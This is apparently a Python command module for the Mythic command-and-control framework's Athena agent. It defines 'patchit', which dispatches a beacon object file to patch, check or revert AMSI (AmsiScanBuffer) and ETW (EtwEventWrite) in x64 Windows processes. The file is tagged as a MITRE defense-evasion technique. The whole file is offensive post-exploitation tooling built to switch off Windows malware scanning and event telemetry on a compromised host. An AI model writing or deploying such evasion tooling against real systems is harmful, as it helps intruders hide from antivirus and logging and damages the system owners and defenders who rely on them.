from mythic_container.MythicCommandBase import *
from ..athena_utils.bof_utilities import CoffCommandBase, generate32bitInt

class PatchItArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="action",
                type=ParameterType.ChooseOne,
                description="Action to perform",
                choices=["check", "all", "amsi", "etw", "revertAll", "revertAmsi", "revertEtw"],
                default_value="check",
            )
        ]

    async def parse_arguments(self):
        if len(self.command_line) > 0:
            if self.command_line[0] == "{":
                self.load_args_from_json_string(self.command_line)
        else:
            self.args["action"].value = self.command_line

            
    
    async def parse_dictionary(self, dictionary):
        self.load_args_from_dictionary(dictionary)

class PatchItCommand(CoffCommandBase):
    cmd = "patchit"
    needs_admin = False
    help_cmd = """All-in-one to patch, check and revert AMSI and ETW for x64 process
Available Commands:" .
Check if AMSI & ETW are patched:      patchit check
Patch AMSI and ETW:                   patchit all
Patch AMSI (AmsiScanBuffer):          patchit amsi
Patch ETW (EtwEventWrite):            patchit etw
Revert patched AMSI & ETW:            patchit revertAll
Revert patched AMSI:                  patchit revertAmsi
Revert patched ETW:                   patchit revertEtw
Note: check command only compares first 4 lines of addresses of functions"""
    description = """All-in-one to patch, check and revert AMSI and ETW for x64 process"""
    version = 1
    script_only = True
    supported_ui_features = ["T1562.001"]
    author = "@ScriptIdiot"
    argument_class = PatchItArguments
    attackmapping = []
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
        builtin=False,
        load_only=True
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        action_mapping = {
            "check": 1,
            "all": 2,
            "amsi": 3,
            "etw": 4,
            "revertall": 5,
            "revertamsi": 6,
            "revertetw": 7,
        }

        action = taskData.args.get_arg("action").lower()
        if action not in action_mapping:
            raise Exception("Invalid action specified")

        return await self.dispatch_bof(
            taskData,
            "misc_bofs/patchit",
            "patchit.{arch}.o",
            encoded_args=[generate32bitInt(action_mapping[action])],
            supported_archs=("x64",),
        )

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        pass
